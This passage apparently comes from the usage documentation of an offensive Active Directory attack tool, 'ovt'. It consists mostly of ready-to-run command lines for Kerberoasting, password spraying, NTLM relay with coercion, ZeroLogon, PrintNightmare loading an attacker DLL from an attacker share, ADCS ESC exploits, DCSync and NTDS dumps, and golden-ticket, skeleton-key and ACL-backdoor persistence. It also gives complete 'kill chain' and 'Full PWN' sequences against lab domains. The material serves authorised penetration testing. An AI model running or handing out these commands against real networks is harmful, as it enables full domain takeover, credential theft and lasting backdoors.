ovt doctor --checks smb,kerberos,winrm,network --target-dc 192.168.57.10
```

| Flag | Default | What it does |
|---|---|---|
| `--checks`, `-c` | all | Comma-separated: `smb`, `kerberos`, `winrm`, `network` |
| `--target-dc` | none | DC to test connectivity against |

---

## Shell Tab Completion (`ovt completions`)

Aliases: `ovt completion`.

```bash
# Print completion script to stdout
ovt completions bash
ovt completions fish
ovt completions zsh
ovt completions powershell
ovt completions elvish

# Write directly to a file
ovt completions bash --output ~/.bash_completion.d/ovt.bash
ovt completions zsh --output ~/.zsh/completions/_ovt

# Quick setup (bash)
ovt completions bash >> ~/.bashrc && source ~/.bashrc

# Quick setup (zsh)
ovt completions zsh > "$(brew --prefix)/share/zsh/site-functions/_ovt" && compinit

# Quick setup (fish)
ovt completions fish > ~/.config/fish/completions/ovt.fish

# Quick setup (PowerShell)
ovt completions powershell >> $PROFILE
```

| Flag | What it does |
|---|---|
| `<shell>` (required) | One of: `bash`, `fish`, `zsh`, `powershell`, `elvish` |
| `--output`, `-o` | Write script to file instead of stdout |

---

## Auth & Credential Options

All commands support these authentication methods:

```bash
# Password authentication (default)
-A password -u vagrant -p vagrant

# NTLM hash / Pass-the-Hash
-A hash -u administrator --nt-hash "8846f7eaee8fb117ad06bdd830b7586c"

# Kerberos ticket
-A ticket --ticket ./tgt.kirbi

# Override via environment variables
$env:OT_DC_HOST = "192.168.57.10"
$env:OT_DOMAIN = "sevenkingdoms.local"
$env:OT_USERNAME = "vagrant"
$env:OT_PASSWORD = "vagrant"

# Override via config file
ovt config set dc_host 192.168.57.10
ovt config set domain sevenkingdoms.local
```

---

## Common Workflows

### Initial Recon (no creds)
```bash
ovt enum pre -H 192.168.57.10 -d sevenkingdoms.local
ovt enum anonymous -H 192.168.57.10 -d sevenkingdoms.local
ovt enum null-session -H 192.168.57.10 -d sevenkingdoms.local
ovt kerberos user-enum -H 192.168.57.10 -d sevenkingdoms.local --user-list common.txt
```

### Enumeration with creds
```bash
ovt enum all -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant
ovt reaper -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant
ovt adcs enum -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant
```

### Credential Harvesting
```bash
ovt enum spns -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant
ovt kerberos roast -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant
ovt kerberos asrep-roast -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant
ovt crack --hash-file ./loot/kerberoast_hashes.txt --wordlist rockyou.txt
```

### Lateral Movement
```bash
# SMBExec
ovt exec -t 192.168.57.10 --command "whoami" -d sevenkingdoms.local -u vagrant -p vagrant --method smbexec
ovt exec -t 192.168.57.10 --command "ipconfig" -d sevenkingdoms.local -u vagrant -p vagrant --method wmiexec
ovt smb put -t 192.168.57.10 -l ./beacon.exe -r "C$/Windows/Temp/beacon.exe" -d sevenkingdoms.local -u vagrant -p vagrant
```

### Privilege Escalation
```bash
ovt adcs esc1 --ca "192.168.57.10\SEVENKINGDOMS-CA" --template "User" --target-user "administrator" -H 192.168.57.10 -d sevenkingdoms.local -u administrator -p 'Password123!' --http
ovt gpo write -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant --gpo <GUID> --sysvol <PATH> --command "whoami"
ovt shadow attack -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant --target "target-user"
```

### Dump & PWN
```bash
ovt dump -t 192.168.57.10 dcsync -d sevenkingdoms.local -u administrator -p 'Password123!'
ovt dump -t 192.168.57.10 ntds-vss -d sevenkingdoms.local -u administrator -p 'Password123!'
ovt forge golden --domain-sid <domain-sid> --krbtgt-hash <hash> -d sevenkingdoms.local -u administrator
```

---

## CVE Exploit Quick Reference

Every row below is verified against the live CLI (`ovt <cmd> --help`). Commands assume
`-H <DC>`/`-d <DOMAIN>`/`-u <user>`/`-p <pass>` globals where creds are needed.

### CVE Matrix

| CVE / Technique | ovt one-liner | When to use | Prerequisites |
|---|---|---|---|
| CVE-2020-1472 ZeroLogon | `ovt zerologon check -t DC-IP` then `ovt zerologon probe -t DC-IP`; `ovt zerologon exploit -t DC-IP --force` (DESTRUCTIVE -- restore password after) | Null-session RF+GSS-NegNTLM Netlogon abuse; full domain takeover from nothing | Domain controller reachable on 135/49152+ RPC |
| CVE-2021-1675 / CVE-2021-34527 PrintNightmare | `ovt printnightmare check -t TARGET`; `ovt printnightmare exploit -t TARGET --dll \\ATTACKER\share\evil.dll`; cleanup `ovt printnightmare delete -t TARGET` | Spooler runs attacker DLL as SYSTEM; local admin on any host, RCE on DC when spoolsvc exposed | Spooler running + writable UNC share (`ovt ntlm smb-daemon --share-name evil`) |
| CVE-2021-42278 / 42287 noPac/SamNameSpoof | `ovt forge no-pac --target-dc dc.target.local -d DOMAIN -u USER -p PASS` (one shot); or two-stage `ovt exploit samnamespoof --dc-sam "DC01$"` (omitted `--password` generates a random 24-character password) | Unpatched DC KDC confusion via spoofed sAMAccountName | Machine-account quota > 0; DC unpatched |
| CVE-2026-118148 sMSA link hijack / SPN jacking | `ovt exploit smsa-hijack -H DC -d DOMAIN -u USER -p PASS` (assessment); add `--exploit` to create the link, move the SPN, claim it on an attacker computer, and request a ticket. Use `--no-cleanup` to keep created computers. | Link a new computer to an sMSA, trigger SPN fixup by renaming `dNSHostName`, then claim the freed SPN. | Patched November 2026 (fixed builds 26100.33822, 20348.5870, 17763.9487, 14393.9688); needs Create Computer rights; dry-run by default. |
| CVE-2026-70229 LDAP signing bypass via reauth | `ovt exploit ldap-signing-bypass -H DC -d DOMAIN -u USER -p PASS` | Checks LDAP 389/TCP reachability and DC build against October 2026 KB5126646, then prints operator steps. Assessment only -- the signed-SASL reauth relay is not implemented. | Plain LDAP 389/TCP reachable; DC build below 26100.33650 (WS2025), 20348.5761 (WS2022), 17763.9376 (WS2019), 14393.9612 (WS2016). |
| CVE-2020-17049 Bronze Bit | `ovt forge bronze-bit --spn "cifs/dc.target.local" -d DOMAIN -u USER -p PASS` | S4U2Proxy non-forwardable-flag bypass when RBCD ticket must cross a protected group | Delegation rights + service ticket |
| CVE-2022-26923 Certifried / ESC1 SAN abuse | `ovt adcs esc1 --ca "CA\NAME" --template "User" --target-user administrator -H DC -d DOMAIN -u USER -p PASS --http`; dedicated dNSHostName path: `ovt certifried --ca-url "http://CA/certsrv/" --target-dc-fqdn dc.target.local --template User` | Enroll as another principal (UPN/SAN/dNSHostName spoofing) on vulnerable templates | Web Enrollment reachable; template with ENROLLEE_SUPPLIES_SUBJECT (or dcspoof) |
| ESC6 EDITF_ATTRIBUTESUBJECTALTNAME2 | `ovt adcs esc6 --ca "CA\NAME" --target-user administrator -H DC -d DOMAIN -u USER -p PASS` | CA-wide flag lets any template carry attacker SAN | CA flag enabled (find it: `ovt adcs enum`) |
| ESC8 ADCS relay (NTLM to Web Enrollment) | `ovt ntlm relay --targets "http://DC-IP/certsrv/" --port 8080 --auto-coerce-targets DC-FQDN` | Relay coerced DC machine auth onto certsrv, then PKINIT-get-TGT as the DC | Web Enrollment NTLM + coercion (PrinterBug/PetitPotam); follow up with `ovt kerberos get-tgt --pkinit-cert ... --pkinit-key ...` |
| ESC15 (CVE-2024-49019) Schema V1 SAN | `ovt adcs esc15 --ca "CA\NAME" --template "WebServer" --target-user administrator -H DC -d DOMAIN -u USER -p PASS` | April-2024 patches only half-fixed V1 templates; SAN injection revived | Schema V1 template + unpatched CA |
| CVE-2025-33073 NTLM reflection (SMB) | `ovt ntlm smb-relay --targets "smb://TARGET" --port 445 --auto-coerce-targets TARGET` | Relay machine auth BACK to the originating host (signing enforced but reflection accepted) | Windows hosts missing June-2025 patch |
| CVE-2025-21311 (HTTP-to-LDAP relay EoP) | `ovt ntlm http-relay --targets "http://TARGET/path" --port 8080` | HTTP NTLM handoff where LDAP channel-binding/signing is relaxed | Vulnerable client init auth |
| CVE-2025-24054 NTLM hash disclosure | `ovt ntlm capture --interface eth0` (poisoning on) then drop a crafted `.zip`/`.SCF`/`.searchConnector-ms` on a share/accessible path | Steal NTLMv2 without any relay | Victim opens/imports the file; captured hashes land in stdout + loot |
| CVE-2019-1040 MIC bypass (NTLM tampering) | `ovt ntlm ldap-relay --target DC-IP --port 389` | Relay to LDAP with the MIC stripped -- our LDAP relay strips MIC by default (`--no-signing-bypass` re-enables server checks if you WANT failure) | Unpatched DCs; any NTLM auth you can intercept |
| CVE-2021-1678 (relay-prevention bypass / classic relay) | `ovt ntlm relay --targets "ldap://DC-IP" --port 389` | Generic relay where SMB signing or target policy does not stop you | Vulnerable/unpadded targets |
| CVE-2025-53779 BadSuccessor (dMSA) | `ovt dmsa bad-successor --target "OU=..." -d DOMAIN -H DC -u USER -p PASS` | Delegate dMSA identity escalation in WS2025-only domains | Delegated admin over an OU; KDS root key access via `ovt dmsa golden` |
| CVE-2026-54121 Certighost (CA chase) | `ovt certighost --ca-server CA-FQDN -d DOMAIN -u USER -p PASS` | CA web-enrollment chase fallback when direct ICPR/WebEnrollment fails | CES/NDES reachable + template rights |

### Coercion matrix (all built into the relay commands)

No standalone `trigger-*` subcommands exist -- the relay controller raises the listener
first, then fires the coercion at every host in `--auto-coerce-targets` with the UNC
pointed at your listener IP:

| Trigger | Fired by | Notes |
|---|---|---|
| PrinterBug (MS-RPRN) | `--auto-coerce-targets HOST` on any relay command | Authenticated with `--auto-coerce-domain/user/password`, null-session otherwise |
| PetitPotam (MS-EFSRPC) | same | Chain: HTTPS coercion for ADCS/ESC8 |
| DFSCoerce (MS-DFSNM) | same | Passed after the first two fail |
| ShadowCoerce (MS-FSRVP) | same | WebDAV path, fired when the HTTP relay is active |

Example: `ovt ntlm ldap-relay --target 192.168.57.10 --port 8080 --auto-coerce-targets 192.168.57.22 --auto-coerce-domain sevenkingdoms.local --auto-coerce-user vagrant --auto-coerce-password vagrant`

### Ticket-forging persistence (kill-chain endgame)

| Craft | Command (verified flags) | Needs |
|---|---|---|
| Golden TGT | `ovt forge golden --domain-sid S-1-5-21-X --krbtgt-hash <32hex> [--user administrator] [--output golden.kirbi]` | krbtgt NT hash + domain SID |
| Silver ST | `ovt forge silver --domain-sid S-1-5-21-X --service-hash <32hex> --spn "cifs/TARGET" [--user ...]` | service-account hash + SPN |
| Diamond TGT | `ovt forge diamond -d DOMAIN --domain-sid S-1-5-21-X --user USER --krbtgt-hash <32hex> -u USER -p PASS` | krbtgt key + victim creds (TGT decrypted/PAC-swapped/re-encrypted) |
| DSRM backdoor | `ovt forge dsrm-backdoor --domain-sid S-1-5-21-X --krbtgt-hash <32hex>` | krbtgt hash; syncs DSRM to DA |
| ACL backdoor (DCSync rights) | `ovt forge acl-backdoor --target-dn "CN=..." --trustee "CN=..."` | WriteDacl on domain NC |
| Shadow credentials | `ovt exploit shadow-credentials --target-dn "CN=X,DC=..."` (or lifecycle: `ovt shadow-cred add|list|remove|clear <TARGET>`) | GenericWrite on msDS-KeyCredentialLink |
| Skeleton key | `ovt forge skeleton -H DC -d DOMAIN -u ADMIN -p PASS --payload-path ./payload.dll` | DA session; patches LSASS (`--master-password` default `overthrone`) |
| KRBTGT key rotation | `ovt forge rotate-ticket --input X.kirbi --old-key <hex> --new-key <hex>` | both keys (16-hex RC4 or 32-hex AES256) |

### ESC coverage quick index

`ovt adcs` ships ESC1-16 plus orchestration -- every variant except the
guidance-only ones (esc4/esc5/esc7/esc14) is directly exploitable; `auto`
scans all of them and picks by severity:

| Command | Role |
|---|---|
| `ovt adcs enum -H DC -d DOMAIN -u USER -p PASS` | Dump templates + CA config, flag misconfigs |
| `ovt adcs auto -H DC -d DOMAIN -u USER -p PASS -U "administrator" --exploit` | Enumerate all ESCs + auto-exploit the worst one |
| `ovt adcs escN ...` | Direct ESC1-16 execution (`--help` per variant for required flags) |
| `ovt adcs request --ca "CA\NAME" ...` | Plain certificate request for testing |
| `ovt adcs get-ca-cert --ca "CA\NAME"` | Pull CA cert via DCOM/SMB pipe |

Rounding out the ESC set: ESC9 (`ovt adcs esc9` -- UPN poisoning with No Security
Extension), ESC10 (weak mapping), ESC11 (ICPR relay), ESC12 (CA key export), ESC13
(OID-to-group link), ESC16 (security extension disabled).

### Zero-Knowledge Kill Chain (No Creds)

```bash
# Step 1: Pre-auth discovery
ovt enum pre -H DC -d DOMAIN

# Step 2: Zero-knowledge user enumeration via Kerberos
ovt kerberos user-enum -H DC -d DOMAIN -U /usr/share/seclists/Usernames/Names/names.txt

# Step 3: Check for no-preauth accounts
ovt kerberos asrep-roast -H DC -d DOMAIN -U ./loot/users.txt

# Step 4: Spray common passwords (lockout-safe)
ovt spray -H DC -d DOMAIN --password 'Season2026!' -U ./loot/users.txt --delay 3000

# Step 5: Crack the AS-REP hashes and mint a TGT from the cracked password
ovt crack --file ./loot/asrep_hashes.txt --wordlist rockyou.txt
ovt forge as-rep-to-tgt --cracked-password 'P@ssword' --hash '$krb5asrep$...' --output user.kirbi
```

### Full PWN (Assumes vagrant:vagrant)

```bash
# 1. Full domain enumeration
ovt enum all -H DC -d DOMAIN -u vagrant -p vagrant
ovt adcs auto -H DC -d DOMAIN -u vagrant -p vagrant -U "administrator" --exploit

# 2. Kerberoast + crack
ovt kerberos roast -H DC -d DOMAIN -u vagrant -p vagrant
ovt crack --file ./loot/kerberoast_hashes.txt --wordlist rockyou.txt

# 3. Lateral movement
ovt exec -t DC -c "whoami" -d DOMAIN -u vagrant -p vagrant

# 4. Credential dump (VSS shadow copy if DRSUAPI unavailable)
ovt dump -t DC ntds-vss -d DOMAIN -u vagrant -p vagrant

# 5. Persist (krbtgt hash from the dump)
ovt forge golden --domain-sid S-1-5-21-<sid> --krbtgt-hash <hash> -d DOMAIN -u administrator

# 6. Report
ovt report --format pdf --output engagement-report.pdf
```

---

## Quick Reference Card

```bash
# === RECON ===
ovt scan --targets DC                                  # No-creds port/null-session triage
ovt enum pre -H DC                                     # No-creds AD service triage
ovt enum anonymous -H DC                               # Anonymous LDAP RootDSE probe
ovt enum null-session -H DC                            # Null-session RID range probe
ovt enum all -H DC -d DOMAIN -u USER -p PASS           # Enumerate everything
ovt reaper -H DC -d DOMAIN -u USER -p PASS             # Full LDAP reaper
ovt rid -H DC --null-session                           # RID cycling no-creds

# === KERBEROS ===
ovt kerberos roast -H DC -d DOMAIN -u USER -p PASS     # Kerberoast
ovt kerberos asrep-roast -H DC -d DOMAIN -u USER       # AS-REP Roast
ovt kerberos get-tgt -H DC -d DOMAIN -u USER -p PASS   # Get TGT
ovt kerberos user-enum -H DC -d DOMAIN                 # Zero-knowledge user enum
ovt crack --file hashes.txt --mode thorough            # Crack offline

# === CERTS ===
ovt adcs enum -H DC -d DOMAIN -u USER -p PASS          # Find vulnerable templates
ovt adcs esc1 --ca CA --template TPL --target-user DA   # ESC1 exploit

# === LATERAL ===
ovt exec -t TARGET -c "whoami" -d DOMAIN -u ADMIN       # Remote exec
ovt shell -t TARGET -d DOMAIN -u ADMIN -p PASS          # Interactive shell
ovt smb admin --targets 10.10.10.0/24                   # Admin check

# === LOOT ===
ovt dump -t DC ntds -d DOMAIN -u DA -p PASS             # Dump NTDS
ovt forge golden --krbtgt-hash HASH --domain-sid SID    # Golden ticket
ovt laps -H DC -d DOMAIN -u USER -p PASS                # Read LAPS

# === ACL & GPO ABUSE ===
ovt acl force-password -t jdoe -n 'NewPass!'             # Force password change
ovt acl add-member -g "CN=Domain Admins,..." -m "CN=..." # Add to group
ovt gpo write -g "Default Policy" --sysvol <path> -c cmd # GPO ImmediateTask

# === AZURE / ENTRA ===
ovt azure enum -H DC -d DOMAIN -u USER -p PASS          # Hybrid identity enum
ovt azure golden-saml -H DC -d DOMAIN -u USER -p PASS   # Golden SAML forge

# === AUTOPWN ===
ovt wizard -t DA --dc-host DC -d DOMAIN -u USER          # Guided mode

# === NTLM RELAY ===
ovt ntlm capture --interface eth0                        # Capture hashes
ovt ntlm relay --targets "smb://TARGET" --port 445       # Relay to target
ovt ntlm ldap-relay --target DC-IP --port 389            # MIC-stripped LDAP relay

# === MISC ===
ovt doctor                                                # Health check
ovt report -o report.pdf --format pdf                     # Generate report
ovt tui --domain DOMAIN                                   # Launch TUI
ovt module run zerologon -t DC                            # Zerologon check
```

---

## Scenario Playbook (`ovt playbook`)

The built-in cheatsheet ships 26 ready-to-run recipes (everything above, pre-assembled
per scenario, with prerequisites and step sequencing). Fully offline:

```bash
# List every recipe (name + summary)
ovt playbook list

# Print one recipe (numbered steps, one-liner commands, notes)
ovt playbook show golden
ovt playbook show samname
```

Aliases: `ovt cheatsheet list|show <name>` too. Recipe names are matched
case-insensitively; unknown names exit non-zero with the available list.

All 26 recipe names: `recon`, `kerberoast`, `asreproast`, `spray`, `dcsync`,
`golden`, `silver`, `diamond`, `skeleton-key`, `lateral` (smbexec/wmiexec/
psexec/winrm tours), `rbcd`, `shadowcred`, `samname` (noPac family),
`zerologon`, `printnightmare`, `certifried`, `adcs`, `relay`, `unconstrained`
(relay-to-DA), `laps`, `mssql`, `offline-dump`, `quick-matrix`, `gpo`, `graph`,
`relay-to-da`. Persistence cleanup round-trips live inside the destructive
recipes (`ovt exploit cleanup <artifact>`).

---

## VulnAD Quick-Start

For the VulnAD lab environment.

```
Kali (attacker)        : 192.168.6.20
WS2025 DC (dc01)       : 192.168.6.10
WS2025 Member (ws01)   : 192.168.5.145
```

### Pre-configured

A TOML config ships at `configs/vulnad.toml`:

```bash
ovt wizard --config configs/vulnad.toml
```

### Manual commands

```bash
# Phase 1: Recon (no creds needed first)
ovt enum pre -H 192.168.6.10
ovt enum anonymous -H 192.168.6.10

# Phase 2: Full enumeration (with creds)
ovt enum all -H 192.168.6.10 -d vulnad.local -u <user> -p '<pass>'

# Phase 3: Kerberoast
ovt kerberos roast -H 192.168.6.10 -d vulnad.local -u <user> -p '<pass>'

# Phase 4: Crack hashes
ovt crack --file ./loot/kerberoast_hashes.txt --mode thorough

# Phase 5: Lateral to member server
ovt exec -t 192.168.5.145 -c "whoami /all" -d vulnad.local -u <user> -p '<pass>'

# Phase 6: DCSync (if you got DA)
ovt dump -t 192.168.6.10 ntds -d vulnad.local -u <da_user> -p '<da_pass>'

# Phase 7: Report
ovt report --format pdf --output vulnad-report.pdf
```